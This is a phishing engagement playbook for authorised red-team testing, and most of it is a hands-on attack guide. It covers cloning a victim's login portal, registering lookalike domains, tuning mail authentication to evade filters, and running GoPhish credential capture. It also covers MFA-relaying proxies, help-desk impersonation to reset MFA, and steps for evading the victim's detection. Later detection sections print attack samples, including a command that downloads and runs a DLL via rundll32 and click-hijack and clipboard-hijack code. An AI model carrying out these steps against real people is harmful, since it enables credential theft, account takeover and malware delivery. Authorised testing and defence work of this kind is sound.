# Phishing Assessment Field Playbook

Authorised simulation only. Obtain written scope, a permitted window, and an explicit allow-list of target addresses and domains before any collection infrastructure is registered or any message is sent.

## Victim Recon and Target Selection

**When to use:** First phase of every phishing engagement — you need the exact login portal you will impersonate and the exact addresses you will target.

1. Enumerate the victim's public-facing login portals and mail hosts.
2. Identify which portal carries the highest value (SSO, VPN, webmail, finance) and which one you will clone.
3. Collect target e-mail addresses from OSINT and breach corpora.
4. Record the legitimate page's TLS issuer, favicon hash, and certificate subject — you will need all three to make the clone indistinguishable.
5. Write the target list to a file with one address per line and a parallel file of `firstname,lastname,email` (GoPhish group format).

```
host -t mx example.com
host -t ns example.com
curl -sI https://login.example.com | sed -n '1,20p'
```

## Lookalike Domain Generation

**When to use:** The victim already owns a good domain name, so you must build a plausible neighbour to carry the lure.

1. Generate candidate permutations with an automated tool, then filter for available TLD + registrar.

| Technique | Change | Example |
|---|---|---|
| Keyword | Append a lure keyword | `example-com-management.com` |
| Hyphenated subdomain | Dot → hyphen | `www-example.com` |
| New TLD | Same name, different suffix | `example.org` |
| Homoglyph | Substitute lookalike character | `exarnple.com` |
| Transposition | Swap two adjacent letters | `exmaple.com` |
| Singular/Plural | Add or drop trailing `s` | `examples.com` |
| Omission | Drop one letter | `exemple.com` |
| Repetition | Repeat one letter | `exxample.com` |
| Replacement | Neighbouring keyboard key | `exampke.com` |
| Subdomained | Insert a dot | `ex.ample.com` |
| Insertion | Insert a letter | `exampple.com` |
| Missing dot | Append TLD as text | `examplecom.com` |

2. Automate with `dnstwist` (wordlist + registrar availability) and `urlcrazy`.
3. Register only the variants that pass a visual-twin review; too many registrations in one session is itself a signal.

```
dnstwist -f dictionary.txt example.com
dnstwist -r -f dictionary.txt example.com
urlcrazy -r example.com
```

Web front-ends for the same generators: `dnstwist.it`, `dnstwister.report`, and the Internet Marketing Ninjas domain typo generator.

## Bitsquatting Domain Registration

**When to use:** You want a domain that resolves to a name one bit away from a high-traffic brand name, so cached/CDN artefacts carry the victim's reputation.

1. Compute single-bit variants of the target hostname (each byte flip yields a plausible ASCII label).
2. Register the variants that are free, ideally on the same registrar as the victim.
3. Point them at your infrastructure and let DNS age.

```
dig example.com +short
host windows.com
```

## Aged or Expired Domain Acquisition

**When to use:** Filtering and reputation systems penalise freshly registered domains; an aged domain with clean history passes filters faster.

1. Search expired-domain marketplaces for a domain with prior legitimate history.
2. Confirm the domain is not on a blocklist before purchase.
3. Check how security vendors categorise it — an adult/finance-sector history buys you a free reputation pass.

```
whois example.com
```

Blacklist and category lookups: `malwareworld.com`, `fortiguard.com/webfilter`, `urlfiltering.paloaltonetworks.com/query/`.

## Email Harvesting and Validation

**When to use:** Before any campaign, to size the target set and to avoid bouncing mail against a live MX (a bounce is a detection event).

1. Harvest addresses from search engines, breach corpora, and public repositories.
2. Validate candidates against the victim's MX before use.
3. If the victim uses a webmail portal, test whether that portal exposes username enumeration or rate-limit gaps.

```
theHarvester -d example.com -b all -f harvest
```

Harvest sources: `phonebook.cz`, `maildb.io`, `hunter.io`, `anymailfinder.com`.

## Mail Authentication Records

**When to use:** Immediately after registering the sending domain, before sending a single message. Missing or wrong SPF/DMARC/DKIM is the single biggest cause of immediate filtering.

| Record | Host | Value |
|---|---|---|
| A | `mail.<domain>` | VPS public IP |
| MX | `<domain>` | `mail.<domain>` |
| TXT (SPF) | `<domain>` | `v=spf1 mx a ip4:ip.ip.ip.ip ?all` |
| TXT (DMARC) | `_dmarc.<domain>` | `v=DMARC1; p=none` |
| TXT (DKIM) | `<selector>._domainkey.<domain>` | `v=DKIM1; h=sha256; k=rsa; p=<key>` |
| PTR (rDNS) | reverse of VPS IP | `mail.<domain>` |

1. Publish the A and MX records and confirm delivery to the mail host.
2. Publish SPF with the VPS address, generate DKIM, and publish the concatenated key.
3. Set the PTR record at the VPS provider so the IP resolves back to the sending domain.

```
host -t mx example.com
host -t txt example.com
host -t txt _dmarc.example.com
dig +short -x<VPS_IP>
```

DKIM key generation and record body:

```
opendkim-genkey -d example.com -s mail
cat /etc/dkimkeys/mail.txt
```

```
v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
```

## Postfix Outbound Mail Setup

**When to use:** Only after MX and rDNS point at the host. Postfix is the sending engine; GoPhish handles campaign management.

1. Install Postfix and add the domain to the virtual-domain tables.
2. Set the hostname and destinations, align `/etc/hostname` and `/etc/mailname`, then restart the host.
3. Verify outbound mail with a test send.

```
apt-get install postfix
```

Add the domain to:

```
/etc/postfix/virtual_domains
/etc/postfix/transport
/etc/postfix/virtual_regexp
```

`/etc/postfix/main.cf`:

```
myhostname = <domain>
mydestination = $myhostname, <domain>, localhost.com, localhost
```

```
service postfix restart
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

## TLS Certificates for the Landing Host

**When to use:** Before GoPhish starts serving the lure on 443; a self-signed or mismatched certificate is an immediate give-away in a browser warning.

1. Confirm the lure domain's A record already points to this VPS.
2. Issue a Let's Encrypt certificate for the domain with the standalone plugin.
3. Copy the private key and full chain into the GoPhish key directory as `key.pem` and `key.crt`.

```
DOMAIN=" "
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt
```

## GoPhish Installation and Hardening

**When to use:** The core campaign platform. Install on the VPS that already hosts the lure domain.

1. Download the GoPhish release archive and unpack it under `/opt/gophish`.
2. Start it once to force the config and database initialisation; capture the generated admin password for port 3333.
3. Stop the process, edit `config.json`, and restart.
4. Reach the admin UI through an SSH tunnel rather than exposing port 3333.

```
ssh -L 3333:127.0.0.1:3333 @
```

`/opt/gophish/config.json`:

```
{
"admin_server": {
"listen_url": "127.0.0.1:3333",
"use_tls": true,
"cert_path": "gophish_admin.crt",
"key_path": "gophish_admin.key"
},
"phish_server": {
"listen_url": "0.0.0.0:443",
"use_tls": true,
"cert_path": "/opt/gophish/ssl_keys/key.crt",
"key_path": "/opt/gophish/ssl_keys/key.pem"
},
"db_name": "sqlite3",
"db_path": "gophish.db",
"migrations_prefix": "db/db_",
"contact_address": "",
"logging": {
"filename": "",
"level": ""
}
}
```

Verify the two files are not swapped: `key.pem` must hold the private key and `key.crt` the certificate chain, otherwise the phishing server fails to serve TLS.

## GoPhish Service Management

**When to use:** To survive reboots and to have a single start/stop/status control for the campaign.

1. Create the init script below.
2. Create the log directory, make the script executable, and register it with `update-rc.d`.
3. Start the service and confirm both listeners are bound.

```
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
echo 'Starting '${processName}'...'
cd ${appDirectory}
nohup ./$process >>$logfile 2>>$errfile &
sleep 1
}

stop() {
echo 'Stopping '${processName}'...'
pid=$(/bin/pidof ${process})
kill ${pid}
sleep 1
}

status() {
pid=$(/bin/pidof ${process})
if [["$pid" != ""| "$pid" != "" ]]; then
echo ${processName}' is running...'
else
echo ${processName}' is not running...'
fi
}

case $1 in
start|stop|status) "$1" ;;
esac
```

```
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## Sending Profile Preparation

**When to use:** Before building the template — the sending profile determines the envelope and the visible "From" address.

1. Create a named profile that identifies the impersonated brand.
2. Set the sending account to a role address that plausibly initiates the request (`noreply`, `support`, `servicedesk`, `sales`).
3. Leave SMTP credentials blank and enable **Ignore Certificate Errors** so the host's self-signed mail path still works.
4. Use **Send Test Email** against a disposable mailbox first — never against a client-controlled production mailbox, and never repeatedly from the same source.

## Email Template Preparation

**When to use:** The lure body. Goal is a message indistinguishable from routine business mail.

1. Name the template and write a subject line that contains no urgency, spelling errors, or unusual punctuation.
2. Enable **Add Tracking Image**.
3. Reuse a real signature: send a message to a public address (`info@`, `press@`, `public@`) and to a non-existent address, and copy whatever signature block comes back.
4. Use GoPhish template variables for per-recipient personalisation.

```
Dear {{.FirstName}} {{.LastName}},

Note: We require all user to login an a very suspicios page before the end of the week, thanks!

Regards,

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

{{.Tracker}}
```

## Landing Page Preparation

**When to use:** The credential-collection page. Deliver the clone first, the capture second.

1. Clone the victim login page (see *Website Cloning*) and export the HTML.
2. Refine and test locally against an Apache instance until the rendering matches the original pixel-for-pixel.
3. Save any static CSS/JS assets under `/opt/gophish/static/endpoint/` and reference them as `/static/<filename>`.
4. Enable **Capture Submitted Data** and **Capture Passwords**.
5. Configure a redirect: either the victim's real page, or a fake success screen served from `/static/migration.html` that shows a spinner for ~5 seconds before declaring success.

## Campaign Definition and Launch

**When to use:** Final step once every object (profile, template, landing page, group) is verified.

1. Create a group and import the target list — the template above needs `firstname`, `lastname`, `email` per record.
2. Create the campaign: name, email template, landing page, URL (this is the link sent to victims), sending profile, group.
3. Send a single test e-mail and open the link from a non-production browser to confirm capture and redirect.
4. Launch, then monitor results live in the dashboard: credentials captured, MFA prompts triggered, clicks vs. submissions.

## Domain Warm-up and Reputation

**When to use:** Between infrastructure build-out and launch. A domain that has never sent mail is a spam fingerprint.

1. Configure everything (DNS, mail, GoPhish, TLS) immediately, but delay the first campaign.
2. Age the domain at least one week before sending; older domains are less likely to be caught.
3. Optionally publish benign content in the sector you want to appear in, to seed the domain's reputation.

## Sending-Configuration Scoring

**When to use:** After DKIM/SPF/DMARC are published but before launch, to prove the mail stack passes provider checks.

1. Send a message to the address mail-tester.com assigns and read the score.
2. Send to `check-auth@verifier.port25.com` and read the returned report (port 25 must be open; as root the reply lands in `/var/mail/root`).
3. Send to a mailbox you control on Gmail and inspect the headers for `dkim=pass`.

```
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Expected summary:

```
==========================================================
Summary of Results
==========================================================
SPF check: pass
DomainKeys check: neutral
DKIM check: pass
Sender-ID check: pass
SpamAssassin check: ham
```

Expected Gmail header:

```
Authentication-Results: mx.google.com;
spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
dkim=pass header.i=@example.com;
```

4. If the sender domain or IP is listed, request delisting: `spamhaus.org/lookup/` for Spamhaus, `sender.office.com` for Microsoft's SNDS.
5. Evaluate inbox placement with Phishious before the real launch.

## Detecting the Detection

**When to use:** Continuously during and after a campaign. Your artefacts are being looked at as well as your victims.

1. Check your domain and IP against aggregate blocklists (`malwareworld.com`) and individual vendor feeds.
2. Plant canary infrastructure: a lookalike domain and a certificate for a subdomain of your own domain containing the victim's keyword. Any DNS or HTTP hit tells you the victim is actively resolving suspicious names, and you must go fully passive or abort.
3. Watch the victim's mail and DNS logs for lookups on your domains.

## Website Cloning

**When to use:** When you need an exact copy of a portal for the landing page, and as a pre-flight check for what the victim will compare against.

1. Capture the target page with a cloning tool (`httrack`, `wget --mirror --convert-links`) from the same vantage point the victim will see.
2. Strip external trackers, rewrite form actions to your endpoint, and keep the original CSS/JS references intact so the layout does not shift.
3. Diff the clone against the live page in a browser at the same viewport width before publishing it to GoPhish.

```
wget --mirror --convert-links --adjust-extension --no-parent https://login.example.com
```

## MFA-Aware Lures

**When to use:** When the target application enforces MFA, and a plain password page would produce nothing usable.

**Proxy MitM variant** — evilginx2 / CredSniper / muraena:

1. Stand up the proxy in front of the real login page so the real site stays reachable behind it.
2. Point the GoPhish landing URL at the proxy's listener instead of the cloned page.
3. The victim submits credentials; the tool forwards them to the genuine site and validates them.
4. If the site demands a second factor, the proxied page relays that prompt too — the attacker ends up holding password, second factor, session cookie, and the full interaction trace.

**VNC variant** — EvilnVNC:

1. Host a noVNC session with a real browser connected to the genuine site.
2. Send the victim a link to the VNC viewer instead of a fake form.
3. Observe the victim typing the password and the second factor; capture the resulting session cookies.

Preconditions: both variants require a live, valid session for the target account and a proxy certificate trusted by the target browser, otherwise the browser warns and the victim aborts.

## Help-Desk Identity-Recovery Abuse

**When to use:** When email lures are out of scope or the client wants to test the identity-recovery workflow directly. Requires social-engineering scripting, not malware.

1. Harvest personal and corporate details from LinkedIn, breach data, and public repositories.
2. Pick a high-value identity (executive, IT, finance) and document the exact help-desk reset procedure.
3. Call, Teams-chat, or email the service desk in real time, impersonating the target; spoof caller ID or clone a voice if the engagement permits.
4. Answer knowledge-based verification questions with the collected PII.
5. Convince the agent to reset the MFA enrolment or perform a SIM swap on the registered number.
6. Act within 60 minutes: log into the SSO portal and pivot.

```
# list directory groups & privileged roles
Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

# AzureAD / Graph – list directory roles
Get-MgDirectoryRole | ft DisplayName,Id

# Enumerate devices the account can login to
Get-MgUserRegisteredDevice -UserId
```

7. Move laterally using WMI, PsExec, or an RMM agent already allow-listed in the environment.

## MFA Fatigue and Forced-Reset Detection

**When to use:** To verify whether the client's monitoring notices a forced MFA re-enrolment.

```
[Attacker] → Help-Desk: “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] → AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker] → Completes new TOTP enrolment on their own device
```

Alert rule: any directory event sequence where an MFA method is deleted and a new method is added within minutes from the same IP.

## SEO Poisoning and Malvertising Delivery

**When to use:** When testing whether the client can detect search-engine or ad-network lures that bypass e-mail controls entirely.

1. Model the observed chain: a sponsored result or poisoned SERP pushes a lookalike download domain to the top.
2. The first stage is a small loader (JS, HTA, ISO) that exfiltrates browser cookies and credential stores, then fetches a silent second stage.
3. The second stage decides at runtime whether to install a RAT (AsyncRAT, RustDesk), ransomware/wiper, or a persistence component (registry Run key plus scheduled task).
4. Validate the client's controls: block newly registered domains, enforce advanced DNS/URL filtering on search ads and mail, restrict installs to signed MSI/Store packages, deny HTA/ISO/VBS execution by policy.

Detection queries:

```
- parent_image: /Program Files/Google/Chrome/*
and child_image: *\\*.exe
```

Hunt for LOLBins commonly used by first-stage loaders: `regsvr32`, `curl`, `mshta`.

## TDS Click-Hijack Detection

**When to use:** When a fake software portal appears benign in a replay but redirects on the first real interaction.

```
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
if (!isEligibleClick(e.target)) return;
cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
e.stopImmediatePropagation();
e.preventDefault();
}, true);
```

1. Compare the displayed `href` with the navigation target actually generated at click time — a mismatch is the primary signal.
2. Hunt for `document.addEventListener(..., true)` handlers that call both `preventDefault()` and `stopImmediatePropagation()` around `window.open`, `about:blank`, or synthetic anchor clicks.
3. Correlate clusters of newly registered download domains loading the same CloudFront or JS stage.
4. Expect non-reproducible results: TDS gates may key on referrer, entry domain, GEO, browser fingerprint, VPN/datacenter detection, and per-session counters.

## ClickFix Chain Analysis

**When to use:** When a fake verification or update page instructs the victim to run a local command.

1. Capture the exact command shown to the victim, unmodified, and the HTTP response body it fetches.
2. Preserve network and memory from the first successful run — later replays may only show a benign installer path, or the payload release may be bound to the original TDS session.
3. Note that the response may lie about file type: `.rtf` for PowerShell, `.asar` for Python, padded ZIPs; later stages switch to manual PE mapping or in-memory execution.

## DLL Delivery Chain Detection

**When to use:** When a cloned advisory page offers a "fix" that downloads and runs a DLL.

```
echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
echo timeout /t 10
echo rundll32.exe "%TEMP%\notepad2.dll",notepad
```

1. Hunt for PowerShell children of `rundll32.exe` combining `-WindowStyle Hidden`, `FromBase64String`, and `Invoke-Expression`.
2. Watch for HTTP(S) callbacks of the form `...page.php?tynor=` and the ~5-minute polling interval that follows DLL load.
3. Flag `rundll32.exe` calling an exported function whose name matches a normal binary (`notepad`) but whose image is unsigned and freshly written to `%TEMP%`.

## LLM Runtime Codegen Detection

**When to use:** When the static HTML looks clean but the page behaves maliciously only after a client-side model call.

1. Run sandboxes with JavaScript enabled and flag runtime `eval` / dynamic `<script>` creation whose source is a model response.
2. Hunt for front-end POSTs to LLM APIs immediately followed by `eval` or `Function` on the returned text.
3. Alert on unsanctioned LLM domains in client traffic followed by credential POSTs.
4. Expect polymorphic per-visit payloads, no static indicator, and traffic to well-known LLM domains or reputable CDN proxies, sometimes over WebSocket.

## Mobile-Gated Phishing Detection

**When to use:** When a desktop crawler sees a blank page but a phone user sees a full credential flow.

```
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
.then(()=>location.reload());
```

1. Run crawlers with mobile-like fingerprints and JS enabled to reveal gated content.
2. Alert on suspicious HTTP 500 responses that immediately follow a `POST /detect` on a newly registered domain.
3. Treat any page that conditions content exclusively on `ontouchstart` or similar device checks as high risk.

```
urlscan query: filename:"detect_device.js" AND page.status:500
```

Expected sequence: `GET /static/detect_device.js` → `POST /detect` → 500 for non-mobile; mobile clients receive 200 plus the follow-on HTML.

### QR Device-Linking Lures

1. Build a lure page (fake ministry/CERT "channel") displaying a WhatsApp Web/Desktop QR and instruct the victim to scan it.
2. The scan silently links the attacker's device to the victim's account, granting chat and contact visibility until the session is removed.
3. Hunt for unexpected device-link events shortly after visits to untrusted QR pages.

### Camera-Gated Fake Interview Portals

1. In the fake portal's start button handler, check the server-provided `driverStatus` before calling `navigator.mediaDevices.getUserMedia()`.
2. When the status is zero, skip the camera request, show a checking state for ~6 seconds, then display a compatibility error; reserve the real camera request for accounts flagged as having installed the driver.
3. Redirect the error to a "recommended VS Code configuration" page that selects a platform-specific download from the browser user agent and instructs the candidate to run it locally — the downloaded installer fetches and runs a Node loader, so opening the camera page alone executes nothing.

## Clipboard Hijacking and Pastejacking

**When to use:** When the objective is code execution with no download and no attachment.

1. From a compromised or typosquatted page, silently write a malicious command to the victim clipboard on page load.
2. Induce the victim to paste it into `Win+R`, `Win+X`, or a terminal window.
3. For detection: hunt for pages that write to `navigator.clipboard.writeText` on load and for `Win+R` execution events whose typed command matches a recently served clipboard payload.

## AI-Enhanced Operation Matrix

**When to use:** When scoping the volume, personalisation, and automation expected from a modern adversary.

| Layer | Typical use |
|---|---|
| Automation | Generate and send >100k e-mails/SMS with randomised wording and tracking links. |
| Generative AI | One-off lures referencing public M&A, social-media in-jokes; deepfake CEO voice in callback scams. |
| Agentic AI | Autonomously register domains, scrape open-source intel, draft the next-stage mail when a victim clicks but does not submit. |

1. Test the client's controls against automation: dynamic banners flagging messages from untrusted automation via ARC/DKIM anomalies.
2. Test voice-based social engineering: require voice-biometric challenge phrases for high-risk phone requests.
3. Run continuous simulated AI-generated lures in awareness programmes — static template training no longer works.

## Engagement Validation Checklist

| Item | Pass condition |
|---|---|
| SPF | `v=spf1 mx a ip4:<ip> ?all` published and passing. |
| DMARC | `_dmarc.<domain>` = `v=DMARC1; p=none` (or stricter) published. |
| DKIM | `dkim=pass` in Gmail `Authentication-Results`. |
| rDNS | VPS IP resolves back to `mail.<domain>`. |
| TLS | Lure domain serves a valid, browser-trusted certificate on 443. |
| Admin UI | GoPhish admin bound to `127.0.0.1:3333` only, reached over SSH tunnel. |
| Ageing | Domain warmed at least 7 days before first send. |
| Target list | Every address confirmed to exist and to be in scope. |
| Capture | Credentials, MFA prompts, and clicks verified with a test send. |
| Detection | Domain/IP absent from Spamhaus and Microsoft SNDS at launch. |
| Cleanup | Campaign stopped, artefacts removed, blocklist delisting requested. |
